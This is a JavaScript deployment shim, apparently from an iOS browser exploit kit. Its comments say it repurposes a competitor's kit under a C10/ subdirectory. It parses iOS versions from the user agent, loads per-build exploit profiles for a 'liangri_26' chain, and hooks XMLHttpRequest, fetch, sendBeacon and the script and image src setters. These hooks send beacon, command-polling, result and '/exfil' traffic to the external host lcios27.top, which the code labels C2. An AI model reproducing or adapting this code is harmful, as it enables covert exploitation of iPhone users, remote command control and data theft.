/**
 * C10 子目录部署适配：boot.js 门控 → C10/b.html，竞品 JS 使用站点根绝对路径。
 * 将 /client/、/chains/、/profiles/ 重映射到 C10/ 下；
 * 日志 → lcios27.top /api/log，C2 → lcios27.top。
 */
(function () {
  'use strict';

  function normalizeBase(b) {
    return String(b || '').replace(/\/$/, '');
  }

  function parseQs() {
    try { return new URLSearchParams(location.search || ''); } catch (e) { return null; }
  }

  function c10Root() {
    var p = location.pathname || '/';
    var idx = p.indexOf('/C10/');
    if (idx >= 0) return p.slice(0, idx + 5);
    var m = p.match(/(.*\/C10\/)/);
    if (m) return m[1];
    if (p.indexOf('/chains/liangri_26/') >= 0) {
      return p.replace(/chains\/liangri_26\/.*$/, '');
    }
    return p.replace(/[^/]+$/, '');
  }

  var ROOT = c10Root();
  if (ROOT.charAt(ROOT.length - 1) !== '/') ROOT += '/';

  var qs = parseQs();
  var API_BASE = normalizeBase(qs && qs.get('apiBase')) || 'https://lcios27.top';
  var C2_BASE = normalizeBase(qs && (qs.get('c2Base') || qs.get('localHost'))) || 'https://lcios27.top';
  var VISITOR_KEY = (qs && (qs.get('visitor_key') || qs.get('vk'))) || '';

  globalThis.C10_ROOT = ROOT;
  globalThis.C10_CHAIN_BASE = ROOT + 'chains/liangri_26/';
  globalThis.apiBase = API_BASE;
  globalThis.localHost = C2_BASE;

  globalThis.parseIOSVersionFromUA = function (ua) {
    ua = ua || '';
    var osMaj = null;
    var osMin = 0;
    var m = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)/i);
    if (!m) m = ua.match(/CPU OS (\d+)[._](\d+)/i);
    if (!m) m = ua.match(/OS (\d+)[._](\d+).*AppleWebKit/i);
    if (m) {
      osMaj = parseInt(m[1], 10);
      osMin = parseInt(m[2], 10);
    }
    var vm = ua.match(/Version\/(\d+)(?:\.(\d+))?/i);
    var verMaj = vm ? parseInt(vm[1], 10) : null;
    var verMin = vm && vm[2] ? parseInt(vm[2], 10) : 0;
    if (verMaj !== null && osMaj !== null && verMaj >= 26 && verMaj > osMaj) {
      return [verMaj, verMin];
    }
    if (osMaj !== null) return [osMaj, osMin];
    var touchMac = false;
    try {
      touchMac = navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1;
    } catch (_e) {}
    if (touchMac && verMaj !== null) return [verMaj, verMin];
    return null;
  };

  var _logEntryID = 0;

  var C2_PATHS = ['/beacon', '/cmd/poll', '/cmd/result', '/exfil', '/result', '/war', '/p'];

  function isStaticPath(path) {
    return path.indexOf('/client/') === 0 ||
      path.indexOf('/chains/') === 0 ||
      path.indexOf('/profiles/') === 0 ||
      path.indexOf('/pe_main') === 0;
  }

  function remapStatic(path) {
    if (path.charAt(0) === '/' && path.charAt(1) !== '/' && isStaticPath(path)) {
      return ROOT + path.slice(1);
    }
    return path;
  }

  function checkinToLog(params) {
    var type = params.get('type') || 'checkin';
    var msg = params.get('msg') || params.get('text') || '';
    var text = msg ? ('[' + type + '] ' + msg) : ('[' + type + ']');
    var out = new URLSearchParams();
    out.set('id', String(_logEntryID++));
    out.set('text', text);
    if (VISITOR_KEY) out.set('visitor_key', VISITOR_KEY);
    return API_BASE + '/api/log?' + out.toString();
  }

  function logHtmlToApi(params) {
    var out = new URLSearchParams(params);
    if (!out.has('id')) out.set('id', String(_logEntryID++));
    if (VISITOR_KEY) out.set('visitor_key', VISITOR_KEY);
    var q = out.toString();
    return API_BASE + '/api/log' + (q ? '?' + q : '');
  }

  function isC2Path(path) {
    for (var i = 0; i < C2_PATHS.length; i++) {
      if (path === C2_PATHS[i] || path.indexOf(C2_PATHS[i] + '/') === 0) return true;
    }
    return false;
  }

  function rewriteUrl(url) {
    if (typeof url !== 'string' || !url) return url;

    try {
      var abs = url.charAt(0) !== '/' || (url.charAt(1) === '/');
      var u = abs ? new URL(url) : new URL(url, location.href);
      var path = u.pathname;
      var params = u.searchParams;

      if (path === '/checkin' || path.endsWith('/checkin')) {
        return checkinToLog(params);
      }
      if (path.indexOf('/log.html') >= 0 || path.endsWith('/log.html')) {
        return logHtmlToApi(params);
      }
      if (path.indexOf('/api/') === 0) {
        return API_BASE + path + u.search;
      }
      if (isC2Path(path)) {
        if (!abs || u.origin === location.origin) {
          return C2_BASE + path + u.search;
        }
      }
      if (!abs) {
        return remapStatic(path) + u.search;
      }
    } catch (e) {}

    if (url.charAt(0) === '/' && url.charAt(1) !== '/') {
      var qIdx = url.indexOf('?');
      var pathOnly = qIdx >= 0 ? url.slice(0, qIdx) : url;
      var searchOnly = qIdx >= 0 ? url.slice(qIdx) : '';

      if (pathOnly === '/checkin') {
        return checkinToLog(new URLSearchParams(searchOnly.slice(1)));
      }
      if (pathOnly.indexOf('/log.html') === 0) {
        var rest = pathOnly.slice('/log.html'.length) + searchOnly;
        if (rest.charAt(0) === '?') {
          return logHtmlToApi(new URLSearchParams(rest.slice(1)));
        }
        return API_BASE + '/api/log';
      }
      if (pathOnly.indexOf('/api/') === 0) {
        return API_BASE + url;
      }
      if (isC2Path(pathOnly)) {
        return C2_BASE + url;
      }
      return remapStatic(pathOnly) + searchOnly;
    }

    return url;
  }

  var ox = XMLHttpRequest.prototype.open;
  XMLHttpRequest.prototype.open = function (method, url) {
    if (arguments.length > 1) arguments[1] = rewriteUrl(url);
    return ox.apply(this, arguments);
  };

  if (typeof fetch === 'function') {
    var of = fetch;
    globalThis.fetch = function (input, init) {
      if (typeof input === 'string') input = rewriteUrl(input);
      else if (input && typeof input === 'object' && input.url) {
        input = new Request(rewriteUrl(input.url), input);
      }
      return of.call(this, input, init);
    };
  }

  if (typeof navigator !== 'undefined' && navigator.sendBeacon) {
    var osb = navigator.sendBeacon.bind(navigator);
    navigator.sendBeacon = function (url, data) {
      return osb(rewriteUrl(url), data);
    };
  }

  try {
    var imgDesc = Object.getOwnPropertyDescriptor(HTMLImageElement.prototype, 'src');
    if (imgDesc && imgDesc.set) {
      Object.defineProperty(HTMLImageElement.prototype, 'src', {
        get: imgDesc.get,
        set: function (v) { imgDesc.set.call(this, rewriteUrl(v)); },
        configurable: true
      });
    }
  } catch (e) {}

  try {
    var srcDesc = Object.getOwnPropertyDescriptor(HTMLScriptElement.prototype, 'src');
    if (srcDesc && srcDesc.set) {
      Object.defineProperty(HTMLScriptElement.prototype, 'src', {
        get: srcDesc.get,
        set: function (v) { srcDesc.set.call(this, rewriteUrl(v)); },
        configurable: true
      });
    }
  } catch (e) {}

  globalThis.loadIOSBuildProfile = function (versionParts) {
    if (!versionParts || versionParts.length < 2) return null;
    var versionKey = versionParts[0] + '.' + versionParts[1];
    var fileKey = versionParts[0] + '_' + versionParts[1];
    var commaKey = versionParts[0] + ',' + versionParts[1];
    var buildId = (typeof globalThis.IOS_BUILD_ID !== 'undefined' && globalThis.IOS_BUILD_ID) || '';
    var candidates = [];
    if (buildId) candidates.push('/profiles/ios_' + fileKey + '_' + buildId + '.json');
    candidates.push('/profiles/ios_' + fileKey + '.json');
    globalThis.IOS_BUILD_PROFILES = globalThis.IOS_BUILD_PROFILES || {};
    for (var ci = 0; ci < candidates.length; ci++) {
      try {
        var x = new XMLHttpRequest();
        x.open('GET', candidates[ci] + '?_=' + Date.now(), false);
        x.send(null);
        if (x.status !== 200 || !x.responseText) continue;
        var raw = x.responseText.trim();
        if (!raw || raw.charAt(0) !== '{') continue;
        var profile = JSON.parse(raw);
        globalThis.IOS_BUILD_PROFILES[versionKey] = profile;
        globalThis.IOS_BUILD_PROFILES[commaKey] = profile;
        if (profile.ios) globalThis.IOS_BUILD_PROFILES[profile.ios] = profile;
        if (profile.build) globalThis.IOS_BUILD_PROFILES[profile.build] = profile;
        return profile;
      } catch (e) {}
    }
    return null;
  };
})();
